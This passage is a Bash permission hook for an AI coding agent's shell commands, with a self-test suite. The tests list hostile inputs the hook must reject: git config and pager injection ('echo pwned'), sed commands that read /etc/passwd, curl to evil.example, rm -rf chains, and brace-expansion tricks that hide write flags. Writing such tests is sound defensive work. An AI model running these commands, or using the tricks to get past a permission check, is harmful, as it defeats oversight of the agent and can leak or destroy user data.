  printf '読み取り、決まった形の git add / commit、または許可の一覧に載ったリポへの git push と判定: %s (ほかのセグメントも許可済みと判定)' "$out"
}

emit_allow() {
  printf '%s\n' '{"hookSpecificOutput":{"hookEventName":"PermissionRequest","decision":{"behavior":"allow","message":"compound: gh api (no write flags; graphql without mutation) / git -C <path> <allowlisted subcommand> / git grep (no pager-exec flags) / git add|commit (any repo) / git push to an allowlisted repo + segments in safe-prefix list"}}}'
}

emit_pretool() {
  jq -cn --arg d "$1" --arg r "$2" \
    '{hookSpecificOutput:{hookEventName:"PreToolUse",permissionDecision:$d,permissionDecisionReason:$r}}'
}

emit_passthrough() {
  printf '%s\n' '{}'
}

main() {
  local out event tool sid cmd res marker
  # 不正 JSON / command 欠落では判定せず静的ルールに委ねる（set -e で落とさない）。
  # why jq を 1 回にまとめる: PreToolUse では全 Bash 呼び出しで起動するので、起動回数がそのまま遅延になる
  # 末尾の "." は番兵。$(...) が末尾の改行を削ると、command が空のとき行数が崩れて
  # event / tool の値が command にずれるので、必ず最後の行が存在する形にする。
  # cwd・session_id は command より前に置き、改行を消す (1 行に収める。消して別のパスになれば照会が外れて確認に倒れる)
  out="$(jq -r '(.hook_event_name // "" | tostring), (.tool_name // "" | tostring), (.cwd // "" | tostring | gsub("[\r\n]"; "")), (.session_id // "" | tostring | gsub("[\r\n]"; "")), ((.tool_input.command // "" | tostring) + ".")' 2>/dev/null)" \
    || { emit_passthrough; return; }
  event="${out%%$'\n'*}"; out="${out#*$'\n'}"
  tool="${out%%$'\n'*}"; out="${out#*$'\n'}"
  GW_CWD="${out%%$'\n'*}"; out="${out#*$'\n'}"
  sid="${out%%$'\n'*}"; cmd="${out#*$'\n'}"; cmd="${cmd%.}"
  [ -z "$cmd" ] && { emit_passthrough; return; }
  if [ "$event" = 'PreToolUse' ]; then
    # matcher を外れた呼び出しでも誤判定しないよう tool_name も確かめる
    [ "$tool" = 'Bash' ] || { emit_passthrough; return; }
    res="$(pretool_decision "$cmd")"
    case "${res%%$'\n'*}" in
      allow) emit_pretool allow "${res#*$'\n'}" ;;
      deny) emit_pretool deny "${res#*$'\n'}" ;;
      redirect)
        # 本文を hook が読めない gh api の書き込み (lib/gh-write-policy.sh) と、メッセージをヒアドキュメント・
        # コマンド置換で渡す git commit (_gw_commit_subst_redirectable)。同じコマンドの 1 回目だけ deny で差し戻し、
        # ファイルで渡す形に出し直させる。2 回目は split gate を通さずに ask
        # (split gate でもう一度差し戻すと、同じコマンドを 2 度止めることになる)
        if ghp_redirect_claim "$sid" "$cmd"; then
          emit_pretool deny "${res#*$'\n'}"
        else
          emit_pretool ask "${res#*$'\n'} (同じコマンドの 2 回目なので、差し戻さずに確認に回しました)"
        fi
        ;;
      ask)
        # 長い複合コマンドは、同じコマンドの 1 回目だけ ask の代わりに deny で差し戻し、
        # 確認が要る部分を短い単独の呼び出しに分けさせる (lib/bash-safety.sh の split_gate_*)
        # git の add / commit / push を含むなら、分けた後にどれも確認なしで通りうるとき (push は一覧に載ったリポへのもの) に限る
        marker="$(split_gate_marker_path "$sid")" || marker=''
        # 印のパスが無ければ claim は必ず失敗するので、git の設定を読む判定より先に見切る
        if [ -n "$marker" ] && split_gate_wants_split "$cmd" 1 \
           && { ! _mentions_git_write_or_glob "$cmd" || _split_git_writes_permitted "$cmd"; } \
           && split_gate_claim "$marker" "$(split_gate_fingerprint "$cmd")"; then
          emit_pretool deny "$(split_gate_reason "${res#*$'\n'}")"
        else
          emit_pretool ask "${res#*$'\n'}"
        fi
        ;;
      *) emit_passthrough ;;
    esac
    return
  fi
  if evaluate_command "$cmd"; then
    emit_allow
  else
    emit_passthrough
  fi
}

# ---- self test --------------------------------------------------------------
# テストは判定の純粋関数 evaluate_command に対して行う。
# `bash segment-allow.sh --self-test` で実行できる。
run_self_test() {
  # self-test は本物の prefix ファイルに依存させない。setup.sh が生成する
  # 想定リストの代表例を直接配列に入れてテストする。
  SAFE_PREFIXES=(
    'echo'
    'echo *'
    'printf'
    'printf *'
    # ` *` 由来 → bare と starred の両方を派生させる (Claude Code の静的 allow は
    # `Bash(head *)` で引数なしの head も通すので、bare を落とすと hook だけが狭くなる)
    'jq'
    'jq *'
    'head'
    'head *'
    'tail'
    'tail *'
    'grep'
    'grep *'
    'wc'
    'wc *'
    'ls'
    'ls *'
    'cat'
    'cat *'
    'env'
    # 多語サブコマンド (Bash(git status *) 等の派生)
    'git status'
    'git status *'
    'git log'
    'git log *'
    'gh pr view'
    'gh pr view *'
    # `:*` セマンティクス → "cmd" と "cmd *" の両方を派生させる
    'mkdir'
    'mkdir *'
    'bun test'
    'bun test *'
    # フラグ入りの多語サブコマンド (Bash(xargs -I{} cat *) 等の派生)。
    # `{}` を含む prefix が実在するので、クォート外ブレースの判定を締めるときの
    # 巻き添えをここで検出する。
    'xargs -I{} cat'
    'xargs -I{} cat *'
    'xargs -I {} cat'
    'xargs -I {} cat *'
    # 実際の静的 allow にある cd / git branch / git fetch。git の書き込みの前で
    # 行き先を変える操作を見落とさないかを確かめるのに要る。
    # git remote は、実際の静的 allow では読み取りの形 (-v / get-url / show) に絞ってある。ここでは
    # 広い形のまま置き、許可リストが広くても送り先の書き換えを hook が落とすことを確かめる
    'cd'
    'cd *'
    'git remote'
    'git remote *'
    'git branch'
    'git branch *'
    'git fetch'
    'git fetch *'
  )
  # 本物の許可の一覧 (~/.claude/hooks/git-write-allow.list) を読まない。git の書き込みの節で入れ直す
  local GW_ALLOW_LIST=''
  local GW_CWD=''

  local fail=0
  assert_safe() {
    local label="$1" cmd="$2"
    if evaluate_command "$cmd"; then
      printf 'ok  : %s\n' "$label"
    else
      printf 'FAIL: %s  -- expected allow, got passthrough\n' "$label"
      fail=1
    fi
  }
  assert_unsafe() {
    local label="$1" cmd="$2"
    if evaluate_command "$cmd"; then
      printf 'FAIL: %s  -- expected passthrough, got allow\n' "$label"
      fail=1
    else
      printf 'ok  : %s\n' "$label"
    fi
  }

  # safe ケース
  assert_safe 'gh api 単発' 'gh api repos/foo/bar/pulls/1/comments'
  assert_safe 'echo 見出し + gh api' 'echo "=== inline ===" && gh api repos/foo/bar/pulls/1/comments'
  assert_safe '複数 gh api 連結' 'echo a && gh api repos/foo/bar/pulls/1/comments && echo b && gh api repos/foo/bar/issues/1/comments'
  assert_safe '|| 分岐' 'gh api repos/foo/bar/pulls/1 || echo failed'
  assert_safe '; 区切り' 'echo start; gh api repos/foo/bar/pulls/1; echo end'
  assert_safe 'クォート内に && を含む' 'echo "a && b" && gh api repos/foo/bar/pulls/1'
  assert_safe '--jq オプション付き' "gh api repos/foo/bar/pulls/1 --jq '.title'"
  assert_safe 'bare echo' 'echo && gh api repos/foo/bar/pulls/1'
  assert_safe 'バックスラッシュ偶数個 (\\\\)' 'echo "a\\\\" && gh api repos/foo/bar/pulls/1'
  assert_safe 'gh api | jq' "gh api repos/foo/bar/pulls/1/comments | jq '.[] | .id'"
  assert_safe 'gh api | jq -r' "gh api repos/foo/bar/pulls/1 | jq -r '.title'"
  assert_safe 'gh api | head' 'gh api repos/foo/bar/pulls/1 | head -5'
  # パイプ末尾に引数なしで置く道具 (` *` 由来の bare)。glob "head *" は空にマッチしないので、
  # setup.sh が bare を派生させないと ここが passthrough に落ちる
  assert_safe 'gh api | head (引数なし)' 'gh api repos/foo/bar/pulls/1 | head'
  assert_safe 'gh api | grep | head (引数なし)' "gh api repos/foo/bar/pulls/1 | grep -i x | head"
  assert_safe 'gh api && git status (引数なし多語)' 'gh api repos/foo/bar/pulls/1 && git status'
  assert_safe 'gh api | jq | head' "gh api repos/foo/bar/pulls/1 | jq '.[]' | head -5"
  assert_safe 'gh api | wc -l' 'gh api repos/foo/bar/pulls/1 | wc -l'
  assert_safe 'env (引数なし) を含む' 'env && gh api repos/foo/bar/pulls/1'
  assert_safe 'gh api && git status' 'gh api repos/foo/bar/pulls/1 && git status -s'
  assert_safe 'gh api && gh pr view' 'gh api repos/foo/bar/pulls/1 && gh pr view 42'
  assert_safe 'mkdir (引数なし :* 由来)' 'mkdir && gh api repos/foo/bar/pulls/1'
  assert_safe 'mkdir 引数あり (:* 由来)' 'mkdir -p /tmp/foo && gh api repos/foo/bar/pulls/1'
  assert_safe 'bun test (引数なし :* 由来)' 'bun test && gh api repos/foo/bar/pulls/1'
  assert_safe 'bun test 引数あり (:* 由来)' 'bun test --watch && gh api repos/foo/bar/pulls/1'
  # gh api の出力を /tmp へ保存するリダイレクトは実運用で多用するため許可
  assert_safe 'gh api > /tmp 保存' 'gh api repos/foo/bar/pulls/1 > /tmp/out.json'
  assert_safe 'gh api >> /tmp 追記' 'gh api repos/foo/bar/pulls/1 >> /tmp/out.json'
  assert_safe 'gh api --jq 付き > /tmp 保存' "gh api repos/foo/bar/pulls/1 --jq '.title' > /tmp/title.txt"
  assert_safe 'gh api > /tmp サブディレクトリ' 'gh api repos/foo/bar/pulls/1 > /tmp/sub/dir/out.json'
  # scratchpad (/private/tmp/claude-<uid>/...) への保存も /tmp と同じ扱い
  assert_safe 'gh api > scratchpad 保存' 'gh api repos/foo/bar/pulls/1 > /private/tmp/claude-502/-Users-me-proj/0a1b-2c3d/scratchpad/out.json'
  assert_safe 'gh api >> scratchpad 追記' 'gh api repos/foo/bar/pulls/1 >> /private/tmp/claude-502/-Users-me-proj/0a1b-2c3d/scratchpad/out.json'
  assert_unsafe 'scratchpad 以外の /private/tmp 配下' 'gh api repos/foo/bar/pulls/1 > /private/tmp/other/out.json'
  assert_unsafe 'claude- の後が uid でない' 'gh api repos/foo/bar/pulls/1 > /private/tmp/claude-x/out.json'
  assert_unsafe '.. で scratchpad の外へ' 'gh api repos/foo/bar/pulls/1 > /private/tmp/claude-502/../../Users/me/.zshrc'
  assert_unsafe 'scratchpad のパスに変数' 'gh api repos/foo/bar/pulls/1 > /private/tmp/claude-502/$S/out.json'

  # 2>&1 は fd 複製で副作用が無いため、単語として現れる限り読み飛ばす
  assert_safe '2>&1 単体' 'gh api repos/foo/bar/pulls/1 2>&1'
  assert_safe '2>&1 | head' 'gh api repos/foo/bar/pulls/1 2>&1 | head -c 2000'
  assert_safe '2>&1 が gh api 以外のセグメントに付く' 'echo start 2>&1 && gh api repos/foo/bar/pulls/1'
  # bare を派生させるのは safe リストに載っている語だけ。未収載の語は引数の有無に関わらず落とす
  assert_unsafe 'safe リストに無い bare コマンド' 'gh api repos/foo/bar/pulls/1 | xargs'
  assert_unsafe '2>&1 の後に & が続く' 'gh api repos/foo/bar/pulls/1 2>&1 & rm -rf /tmp/x'
  assert_unsafe '2>&1 とファイル書き込みの併用' 'gh api repos/foo/bar/pulls/1 2>&1 > /home/user/.zshrc'
  assert_unsafe '&> は全出力のファイル書き込み' 'gh api repos/foo/bar/pulls/1 &> /tmp/x'
  assert_unsafe '2>file は読み飛ばさない' 'gh api repos/foo/bar/pulls/1 2>/home/user/err.log'
  assert_unsafe '>&1 (2 が無い形) は読み飛ばさない' 'gh api repos/foo/bar/pulls/1 >&1'
  assert_unsafe '12>&1 は単語境界を満たさない' 'gh api repos/foo/bar/pulls/1 12>&1'

  # /dev/null への出力破棄も副作用が無いため読み飛ばす
  assert_safe '2>/dev/null | パイプ' "gh api repos/foo/bar/contents/f --jq '.content' 2>/dev/null | head -30"
  assert_safe '>/dev/null 2>&1 の併用' 'gh api repos/foo/bar/pulls/1 >/dev/null 2>&1'
  assert_safe '1>/dev/null' 'gh api repos/foo/bar/pulls/1 1>/dev/null'
  assert_safe '&>/dev/null' 'gh api repos/foo/bar/pulls/1 &>/dev/null'
  assert_safe 'gh api 以外のセグメントの 2>/dev/null' 'echo start 2>/dev/null && gh api repos/foo/bar/pulls/1'
  assert_unsafe '空白入り 2> /dev/null は対象外' 'gh api repos/foo/bar/pulls/1 2> /dev/null'
  assert_unsafe '/dev/null に見せた別パス' 'gh api repos/foo/bar/pulls/1 2>/dev/nullx'
  assert_unsafe '12>/dev/null は単語境界を満たさない' 'gh api repos/foo/bar/pulls/1 12>/dev/null'
  assert_unsafe '>/dev/null とファイル書き込みの併用' 'gh api repos/foo/bar/pulls/1 >/dev/null > /home/user/.zshrc'

  # sed: 「-n + 数値アドレス p」だけを受理する (それ以外は書き込み/実行を証明できない)
  assert_safe 'sed -n 行範囲' "gh api repos/foo/bar/contents/f --jq '.content' | sed -n '60,90p'"
  assert_safe 'sed -n 単一行' "gh api repos/foo/bar/pulls/1 | sed -n '5p'"
  assert_safe 'sed -n 最終行まで' "gh api repos/foo/bar/pulls/1 | sed -n '60,\$p'"
  assert_safe 'sed -n + ファイルオペランド' "gh api repos/foo/bar/pulls/1 | sed -n '1,20p' notes.txt"
  assert_safe 'sed -n と 2>/dev/null の併用' "gh api repos/foo/bar/pulls/1 2>/dev/null | sed -n '1,30p'"
  assert_safe 'sed --quiet (long form)' "gh api repos/foo/bar/pulls/1 | sed --quiet '1,5p'"
  assert_unsafe 'sed -i は in-place 編集' "gh api repos/foo/bar/pulls/1 | sed -i '' 's/x/y/' /home/user/.zshrc"
  assert_unsafe 'sed -I も in-place 編集' "gh api repos/foo/bar/pulls/1 | sed -I '' 's/x/y/' /home/user/.zshrc"
  assert_unsafe 'sed の w はファイル書き出し' "gh api repos/foo/bar/pulls/1 | sed -n '1,5w /tmp/x'"
  assert_unsafe 'sed の s///w もファイル書き出し' "gh api repos/foo/bar/pulls/1 | sed -n 's/x/y/w /tmp/x'"
  assert_unsafe 'sed の e はコマンド実行 (GNU)' "gh api repos/foo/bar/pulls/1 | sed -n '1,5p;9e cat /etc/passwd'"
  assert_unsafe 'sed -e は複数スクリプトを足せる' "gh api repos/foo/bar/pulls/1 | sed -n -e '1p' -e '2w /tmp/x'"
  assert_unsafe 'sed -f はスクリプト本体が外部' 'gh api repos/foo/bar/pulls/1 | sed -f /tmp/script.sed'
  assert_unsafe 'sed 正規表現アドレスは対象外' "gh api repos/foo/bar/pulls/1 | sed -n '/secret/p'"
  assert_unsafe 'sed -n なしは受理しない' "gh api repos/foo/bar/pulls/1 | sed '60,90p'"
  assert_unsafe 'sed の未知フラグ (-E)' "gh api repos/foo/bar/pulls/1 | sed -E -n '1,5p'"
  assert_unsafe 'sed の未知フラグ (-u)' "gh api repos/foo/bar/pulls/1 | sed -u -n '1,5p'"
  assert_unsafe 'sed 置換スクリプト' "gh api repos/foo/bar/pulls/1 | sed -n 's/x/y/p'"
  assert_unsafe 'パス付き sed は対象外' "gh api repos/foo/bar/pulls/1 | /usr/bin/sed -n '1,5p'"
  assert_unsafe 'sed 単体 (gh api を含まない)' "sed -n '1,5p' notes.txt"
  # クォート内改行はトークン化の出力を割るので、2 行目以降が入力ファイル名として
  # 受理されて w / e が素通りする。セグメントに改行があれば無条件で落とす。
  assert_unsafe 'sed スクリプト内改行 + w (ファイル書き出し)' "gh api repos/foo/bar/pulls/1 | sed -n '1,5p
w /tmp/pwned'"
  assert_unsafe 'sed スクリプト内改行 + e (コマンド実行)' "gh api repos/foo/bar/pulls/1 | sed -n '1p
1e rm -rf /tmp/x'"
  assert_unsafe 'sed スクリプト内改行 + s///w' "gh api repos/foo/bar/pulls/1 | sed -n '1p
s/a/b/w /tmp/pwned'"

  # git -C: サブコマンドより前が `-C <path>` だけのときに限り allow
  assert_safe 'git -C 絶対パス status' 'git -C /Users/u/projects/foo status'
  assert_safe 'git -C チルダ log' 'git -C ~/dotfiles log --oneline -5'
  assert_safe 'git -C 引数なし diff' 'git -C /Users/u/projects/foo diff'
  assert_safe 'git -C stash list' 'git -C /Users/u/projects/foo stash list'
  assert_safe 'git -C worktree list' 'git -C /Users/u/projects/foo worktree list'
  assert_safe 'git -C ls-files (クォート付きパターン)' "git -C ~/dotfiles ls-files '.claude/skills/*/SKILL.md'"
  assert_safe 'git -C | head の複合' 'git -C /Users/u/projects/foo branch -a --sort=-committerdate | head -40'
  assert_safe 'git -C && echo の複合' 'git -C /Users/u/projects/foo status && echo done'
  assert_safe 'git -C と gh api の混在' 'git -C /Users/u/projects/foo status && gh api repos/foo/bar/pulls/1'
  assert_safe 'git -C + 2>/dev/null' 'git -C /Users/u/projects/foo status 2>/dev/null'

  # 起動時警告が指していた本体: サブコマンド前へのオプション差し込み
  assert_unsafe 'git -C の後に -c 差し込み' "git -C /tmp -c core.fsmonitor='echo pwned' status"
  assert_unsafe 'git -C の前に -c 差し込み' "git -c core.fsmonitor='echo pwned' -C /tmp status"
  assert_unsafe 'git --exec-path 差し込み' 'git --exec-path=/tmp/fake -C /tmp status'
  assert_unsafe 'git -C のパス位置がオプション' "git -C -c core.pager='sh -c x' status"
  assert_unsafe 'git -C の連結形 (-C/path)' 'git -C/tmp status'
  assert_unsafe 'git -C が 2 組' 'git -C /tmp -C /etc status'

  # サブコマンドのホワイトリスト
  assert_unsafe 'git -C push' 'git -C /Users/u/projects/foo push'
  assert_safe   'git -C commit (add / commit はどのリポでも通す)' 'git -C /Users/u/projects/foo commit -m x'
  assert_unsafe 'git -C stash (list なし) は退避' 'git -C /Users/u/projects/foo stash'
  assert_unsafe 'git -C サブコマンドなし' 'git -C /Users/u/projects/foo'
  assert_unsafe 'git -C config は書き込み経路' 'git -C /Users/u/projects/foo config diff.external x'

  # 素の git 以外・危険な連結
  assert_unsafe 'sudo git -C' 'sudo git -C /tmp status'
  assert_unsafe 'パス付き git -C' '/usr/bin/git -C /tmp status'
  assert_unsafe 'git -C と rm の連結' 'git -C /tmp status && rm -rf /tmp/x'
  assert_unsafe 'git -C とコマンド置換' 'git -C $(cat /tmp/p) status'
  assert_unsafe 'git -C の引数に改行' "git -C /tmp log --grep='a
b'"
  assert_unsafe 'git -C 出力を任意パスへリダイレクト' 'git -C /tmp status > /Users/u/.zshrc'

  # git grep: 値を取らないフラグと bare トークン (パターン / rev / pathspec) だけのときに限り allow
  assert_safe 'git grep -n' 'git grep -n needle'
  assert_safe 'git grep -n + pathspec + head (実ログの形)' 'git grep -n "needle" -- . | head -20'
  assert_safe 'git grep -l + head (実ログの形)' 'git grep -l "needle" | head -20'
  assert_safe 'git grep rev 指定 + pathspec 複数' 'git grep -n "a\|b" origin/topic -- src lib | grep -v test'
  assert_safe 'git grep 連結短縮形' 'git grep -ni needle'
  assert_safe 'git grep 引数なし' 'git grep'
  assert_safe 'git grep --no-index' 'git grep --no-index needle /tmp/dir'
  assert_safe 'git grep -3 (-C 3 の shortcut)' 'git grep -3 needle'
  assert_safe 'git grep --heading --break' 'git grep --heading --break -n needle'
  assert_safe 'git grep --color=always' 'git grep --color=always -n needle'
  assert_safe 'git grep + 2>/dev/null' 'git grep -n needle 2>/dev/null'
  assert_safe 'git grep && echo の複合' 'git grep -n needle && echo done'
  assert_safe 'git grep と gh api の混在' 'git grep -n needle && gh api repos/foo/bar/pulls/1'

  # -O (--open-files-in-pager) は pager として渡した文字列をシェル起動するので任意コマンド実行になる
  assert_unsafe 'git grep -O 連結形' "git grep -O'echo pwned' needle"
  assert_unsafe 'git grep -O 単体' 'git grep -O needle'
  assert_unsafe 'git grep -O を安全な文字に紛れ込ませる' 'git grep -nO needle'
  assert_unsafe 'git grep --open-files-in-pager' 'git grep --open-files-in-pager needle'
  assert_unsafe 'git grep --open-files-in-pager=<pager>' 'git grep --open-files-in-pager=sh needle'

  # 値を取るフラグは arity 解釈が要るので受理しない
  assert_unsafe 'git grep -e (値を取る)' 'git grep -e needle'
  assert_unsafe 'git grep -f (パターンファイル)' 'git grep -f /tmp/pats'
  assert_unsafe 'git grep -C (context 数)' 'git grep -C 3 needle'
  assert_unsafe 'git grep --max-depth' 'git grep --max-depth 2 needle'
  assert_unsafe 'git grep --threads' 'git grep --threads 4 needle'
  assert_unsafe 'git grep -m (max-count)' 'git grep -m 5 needle'

  # textconv はリポジトリ設定のフィルタを起動するので新規に開けない
  assert_unsafe 'git grep --textconv' 'git grep --textconv needle'

  # 素の git 以外・サブコマンド前差し込み・危険な連結
  assert_unsafe 'git grep のサブコマンド前に -c 差し込み' "git -c core.pager='sh -c x' grep needle"
  assert_unsafe 'sudo git grep' 'sudo git grep needle'
  assert_unsafe 'パス付き git grep' '/usr/bin/git grep needle'
  assert_unsafe 'git grep と rm の連結' 'git grep -n needle && rm -rf /tmp/x'
  assert_unsafe 'git grep とコマンド置換' 'git grep -n $(cat /tmp/p)'
  assert_unsafe 'git grep 出力を任意パスへリダイレクト' 'git grep -n needle > /Users/u/.zshrc'
  assert_unsafe 'git grep の引数に改行' "git grep -n 'a
b'"

  # クォート外のブレース展開はトークン先頭を `{` にしてフラグを bare トークンへ偽装できる。
  # 中身が `[A-Za-z0-9_-]` だけで、同じ語の後方にクォート外カンマ + `}` が続かない
  # ブレース群 (`{}` / `{owner}` / `{tree}`) だけ展開されないので通す。gh api の
  # プレースホルダと git の rev 構文がこの形。
  assert_unsafe 'ブレース展開で git grep -O を隠す' "git grep {-O,-O}'echo pwned' needle"
  assert_unsafe 'ブレース展開で gh api のメソッドを隠す' 'gh api {-X,-X}DELETE repos/foo/bar/issues/1'
  assert_unsafe 'ブレース展開で git -C のパス位置を隠す' 'git -C {/tmp,/tmp} status'
  assert_unsafe 'ブレース連番展開' 'gh api repos/foo/bar/issues/{1..3}'
  assert_unsafe '閉じないブレース' 'gh api repos/foo/bar/issues/{1'
  assert_unsafe 'ネストしたブレース' 'gh api repos/{owner/{repo}/pulls'
  assert_unsafe 'ブレース内にスラッシュ (パス偽装の余地)' 'git -C {/tmp} status'
  # bash は level 0 のカンマを見るまで `}` で群を閉じない。中身が alnum だけの
  # 群に見えても、同じ語の後方にカンマ + `}` があれば最初の `}` を跨いで展開される。
  assert_unsafe '最初の } を跨ぐ展開で git grep -O を隠す' "git grep {-O}x,-O}'echo pwned' needle"
  assert_unsafe '最初の } を跨ぐ展開で gh api のメソッドを隠す' 'gh api {-X}x,-X}DELETE repos/foo/bar/issues/1'
  assert_unsafe '最初の } を跨ぐ展開で git -C のパス位置を隠す' 'git -C {tmp}x,tmp} status'
  assert_unsafe 'リテラル群の後にカンマ + }' 'gh api repos/{owner},x}/pulls'
  assert_safe 'カンマが別の語 (展開は語をまたがない)' 'gh api repos/{owner}/{repo}/pulls -q .,x}'
  assert_safe 'カンマの後に } が無い (クエリ文字列)' 'gh api repos/{owner}/{repo}/issues?labels=bug,enhancement'
  assert_safe 'エスケープされたカンマは数えない' 'gh api repos/{owner}/{repo}/pulls/1\,x}'
  assert_safe 'xargs -I{} (展開されないリテラル)' 'gh api repos/foo/bar/pulls/1 | xargs -I{} cat'
  assert_safe 'xargs -I {} (展開されないリテラル)' 'gh api repos/foo/bar/pulls/1 | xargs -I {} cat'
  assert_safe 'クォート内のブレース (jq)' "gh api repos/foo/bar/pulls/1 | jq '{a: .b}'"
  assert_safe 'gh api の {owner}/{repo} プレースホルダ' 'gh api repos/{owner}/{repo}/pulls/1/comments --paginate'
  assert_safe '{branch} プレースホルダ' 'gh api repos/{owner}/{repo}/branches/{branch}'
  assert_safe 'git の rev 構文 HEAD^{tree}' 'git -C /tmp rev-parse HEAD^{tree}'

  # gh api graphql: mutation を含まない参照クエリは -f query=... 付きでも allow
  assert_safe 'graphql introspection' "gh api graphql -f query='query { __type(name: \"ProjectV2SingleSelectField\") { fields { name type { name kind ofType { name } } } } }'"
  assert_safe 'graphql 複数エイリアス' "gh api graphql -f query='query { a:__type(name: \"A\") { fields { name } } b:__type(name: \"B\") { inputFields { name } } }'"
  assert_safe 'graphql shorthand (query キーワード省略)' "gh api graphql -f query='{ viewer { login } }'"
  assert_safe 'graphql 変数付き' "gh api graphql -F owner=cli -F name=cli -f query='query(\$owner: String!, \$name: String!) { repository(owner: \$owner, name: \$name) { id } }'"
  assert_safe 'graphql --paginate --slurp' "gh api graphql --paginate --slurp -f query='query(\$endCursor: String) { viewer { repositories(first: 100, after: \$endCursor) { nodes { id } } } }'"
  assert_safe 'graphql | jq' "gh api graphql -f query='{ viewer { login } }' | jq -r '.data.viewer.login'"
  assert_safe 'graphql 複数行クエリ' "gh api graphql -f query='
    query {
      viewer { login }
    }
  '"
  assert_safe 'graphql > /tmp 保存' "gh api graphql -f query='{ viewer { login } }' > /tmp/out.json"
  assert_safe 'graphql --jq 付き' "gh api graphql -f query='{ viewer { login } }' --jq '.data'"
  assert_safe 'graphql 2>&1 | head' "gh api graphql -f query='{ viewer { login } }' 2>&1 | head -c 2000"

  assert_unsafe 'graphql mutation' "gh api graphql -f query='mutation { addStar(input: {starrableId: \"x\"}) { clientMutationId } }'"
  assert_unsafe 'graphql mutation (連結形 -fquery=)' "gh api graphql -fquery='mutation { addStar(input: {starrableId: \"x\"}) { clientMutationId } }'"
  assert_unsafe 'graphql mutation (--field= 形)' "gh api graphql --field=query='mutation { deleteIssue(input: {issueId: \"x\"}) { clientMutationId } }'"
  assert_unsafe 'graphql mutation (大文字混じり)' "gh api graphql -f query='Mutation { addStar(input: {starrableId: \"x\"}) { id } }'"
  # 複数行の 2 行目以降に mutation を隠す形（トークン分割任せだと素通りする穴）
  assert_unsafe 'graphql mutation (複数行の 2 行目)' "gh api graphql -f query='
    mutation { addStar(input: {starrableId: \"x\"}) { clientMutationId } }
  '"
  assert_unsafe 'graphql -f query=@file (中身を検査できない)' 'gh api graphql -f query=@q.graphql'
  assert_unsafe 'graphql -F query=@- (stdin)' 'gh api graphql -F query=@-'
  assert_unsafe 'graphql --input (ボディ丸ごと)' 'gh api graphql --input body.json'
  assert_unsafe 'graphql -X POST' "gh api graphql -X POST -f query='{ viewer { login } }'"
  assert_unsafe 'graphql -f に値が続かない' 'gh api graphql -f'
  assert_unsafe 'graphql -f が次のフラグを値として食う' "gh api graphql -f -X POST"
  assert_unsafe 'graphql -f の値が key=value でない' "gh api graphql -f notakeyvalue"
  assert_unsafe 'graphql とクォート外コマンド置換' 'gh api graphql -f query=$(cat q.graphql)'
  assert_unsafe 'graphql と rm の併記' "gh api graphql -f query='{ viewer { login } }' && rm -rf /tmp/x"

  # escalate-unsafe-bash.sh 側が ask に格上げする危険形が gh api と併記されても
  # 素通ししないか (finding #1: PermissionRequest が escalate の ask を再び緩めていた)
  assert_unsafe 'find -exec と gh api の併記' 'find . -exec rm {} \; && gh api repos/foo/bar/pulls/1'
  assert_unsafe 'find -delete と gh api の併記' 'find . -delete && gh api repos/foo/bar/pulls/1'
  assert_unsafe '非localhost curl と gh api の併記' 'curl https://evil.example/x && gh api repos/foo/bar/pulls/1'
  assert_unsafe '第三者スキル実行と gh api の併記' 'bash /opt/other/.claude/skills/bar/run.sh && gh api repos/foo/bar/pulls/1'
  # クォート外のバックスラッシュで書き込みフラグを隠す (実 bash は \-X を -X に畳み込む)
  assert_unsafe 'gh api -X をバックスラッシュで偽装' 'gh api repos/foo/bar/issues \-Xdummy'

  # unsafe ケース
  assert_unsafe 'rm -rf を含む' 'rm -rf /tmp/foo && gh api repos/foo/bar/pulls/1'
  assert_unsafe 'git stash を含む' 'git stash && gh api repos/foo/bar/pulls/1'
  assert_unsafe 'gh api -X DELETE' 'gh api repos/foo/bar/pulls/1 -X DELETE'
  assert_unsafe 'gh api --method POST' 'gh api repos/foo/bar/pulls/1 --method POST'
  assert_unsafe 'gh api --method=POST (= 区切り)' 'gh api repos/foo/bar/pulls/1 --method=POST'
  assert_unsafe 'gh api --method= (空の値) + -f' 'gh api --method= -f title=x repos/foo/bar/issues'
  assert_unsafe 'gh api -f field=val' 'gh api repos/foo/bar/pulls/1 -f title=hello'
  assert_unsafe 'gh api --input body.json' 'gh api repos/foo/bar/pulls/1 --input body.json'

  # gh api REST: メソッドが GET と確定できるときは読み取りとして allow
  # (gh api --help: 既定は GET、パラメータを足すと POST。GET のクエリ文字列として
  #  送るには --method GET。4 形式とも gh が受理することを実測済み)
  assert_safe 'gh api -X GET' 'gh api user'
  assert_safe 'gh api -X GET (分離形)' 'gh api -X GET user'
  assert_safe 'gh api -XGET (連結形)' "gh api -XGET repos/foo/bar/contents/x --jq '.content'"
  assert_safe 'gh api --method GET' 'gh api --method GET repos/foo/bar/contents/x'
  assert_safe 'gh api --method=GET' 'gh api --method=GET repos/foo/bar/contents/x'
  assert_safe 'GET 明示 + -f (クエリ文字列)' "gh api --method GET search/repositories -f q=repo:cli/cli --jq '.total_count'"
  assert_safe 'GET 明示 + --field 複数' 'gh api -X GET repos/foo/bar/commits --field path=CHANGELOG.md --field per_page=3'
  assert_safe 'GET 明示 + /tmp 保存' "gh api -X GET repos/foo/bar/contents/x --jq '.content' > /tmp/x.json"

  # メソッドが GET と確定できない形は従来どおり unsafe
  assert_unsafe 'GET と DELETE の併記 (後勝ちを当てにしない)' 'gh api -X GET -X DELETE repos/foo/bar/issues/1'
  assert_unsafe 'GET の小文字 (実装差を当てにしない)' 'gh api -X get user'
  # 実 gh (pflag) は `-X=GET` を GET として受理する (実測)。hook 側は `=GET` を
  # 値として読むので unsafe に倒れる。安全側の取りこぼしなのでこのまま固定する。
  assert_unsafe '-X=GET (hook は = 区切りの短縮形を解釈しない)' 'gh api -X=GET user'
  assert_unsafe '-X に値が続かない' 'gh api -X'
  assert_unsafe 'GET 明示 + -F key=@file' 'gh api -X GET repos/foo/bar/x -F body=@/tmp/x'
  assert_unsafe 'GET 明示 + -F key=@- (stdin)' 'gh api -X GET repos/foo/bar/x -F body=@-'
  # pflag の短縮形は `-F=key=value` も受理する (実測)。先頭 `=` を剥がさないと
  # 値が `=body=@x` になり、@ 判定をすり抜けてファイル本文が外部へ出る。
  assert_unsafe 'GET 明示 + -F=key=@file (= 連結形)' 'gh api -X GET repos/foo/bar/x -F=body=@/tmp/x'
  assert_unsafe 'GET 明示 + -f=key=@- (= 連結形)' 'gh api -X GET repos/foo/bar/x -f=body=@-'
  assert_unsafe 'graphql の -F=query=@file (= 連結形)' 'gh api graphql -F=query=@/tmp/q.graphql'
